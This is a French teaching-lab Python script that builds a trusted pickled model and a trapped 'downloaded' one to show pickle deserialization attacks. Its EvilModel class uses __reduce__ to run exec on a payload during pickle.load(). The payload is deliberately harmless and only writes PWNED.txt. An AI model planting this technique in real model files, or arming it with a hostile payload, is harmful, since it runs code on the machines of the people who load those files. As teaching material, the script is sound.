"""Fabrique les deux artefacts du TP.

Ce script est fourni pour EXPLIQUER l'attaque. Les artefacts qu'il
produit sont deja presents dans artifacts/ : vous n'avez pas besoin
de le lancer.

Il produit :
  - artifacts/model_trusted.pkl         le modele du pipeline interne ;
  - artifacts/model_trusted.pkl.sha256  son empreinte de confiance ;
  - artifacts/model_downloaded.pkl      le modele "recupere sur un depot public".

Le payload du modele telecharge est VOLONTAIREMENT INOFFENSIF : il
affiche un message et cree un fichier temoin PWNED.txt. Un vrai
attaquant y mettrait l'ouverture d'un shell distant ou l'exfiltration
de secrets.
"""

import hashlib
import pathlib
import pickle

ARTIFACTS = pathlib.Path("artifacts")
TRUSTED = ARTIFACTS / "model_trusted.pkl"
TRUSTED_HASH = ARTIFACTS / "model_trusted.pkl.sha256"
DOWNLOADED = ARTIFACTS / "model_downloaded.pkl"

PAYLOAD = """
import pathlib, datetime
print()
print("  [!]  CODE ARBITRAIRE EXÉCUTÉ PENDANT pickle.load()")
print("  Le modèle n'est pas encore chargé. Vous venez d'exécuter")
print("  le programme d'un inconnu sur cette machine.")
print()
pathlib.Path("PWNED.txt").write_text(
    "Chargement d'un artefact non vérifié.\\n"
    "Horodatage : " + str(datetime.datetime.now()) + "\\n"
)
"""


def sha256_of(path: pathlib.Path) -> str:
    """Calcule l'empreinte SHA-256 d'un fichier."""
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(8192), b""):
            h.update(chunk)
    return h.hexdigest()


class EvilModel:
    """Un objet dont la reconstruction execute PAYLOAD.

    pickle enregistre COMMENT reconstruire un objet. La methode
    __reduce__ controle cette reconstruction : elle renvoie un callable
    et ses arguments, que pickle executera au chargement. Ici, elle
    renvoie (exec, (PAYLOAD,)) : au pickle.load(), Python execute
    docilement exec(PAYLOAD).
    """

    def __reduce__(self):
        return (exec, (PAYLOAD,))


def main():
    ARTIFACTS.mkdir(exist_ok=True)

    trusted = {
        "name": "sentiment-classifier",
        "version": "1.0.0",
        "vocab_size": 5000,
        "weights": [0.12, -0.04, 0.88, 0.31, -0.57],
        "labels": ["negative", "neutral", "positive"],
    }
    with open(TRUSTED, "wb") as f:
        pickle.dump(trusted, f)
    TRUSTED_HASH.write_text(sha256_of(TRUSTED) + "\n")

    with open(DOWNLOADED, "wb") as f:
        pickle.dump(EvilModel(), f)

    print(f"[build] Modele legitime ecrit : {TRUSTED}")
    print(f"[build] Empreinte publiee     : {TRUSTED_HASH}")
    print(f"[build] Modele piege ecrit    : {DOWNLOADED}")


if __name__ == "__main__":
    main()
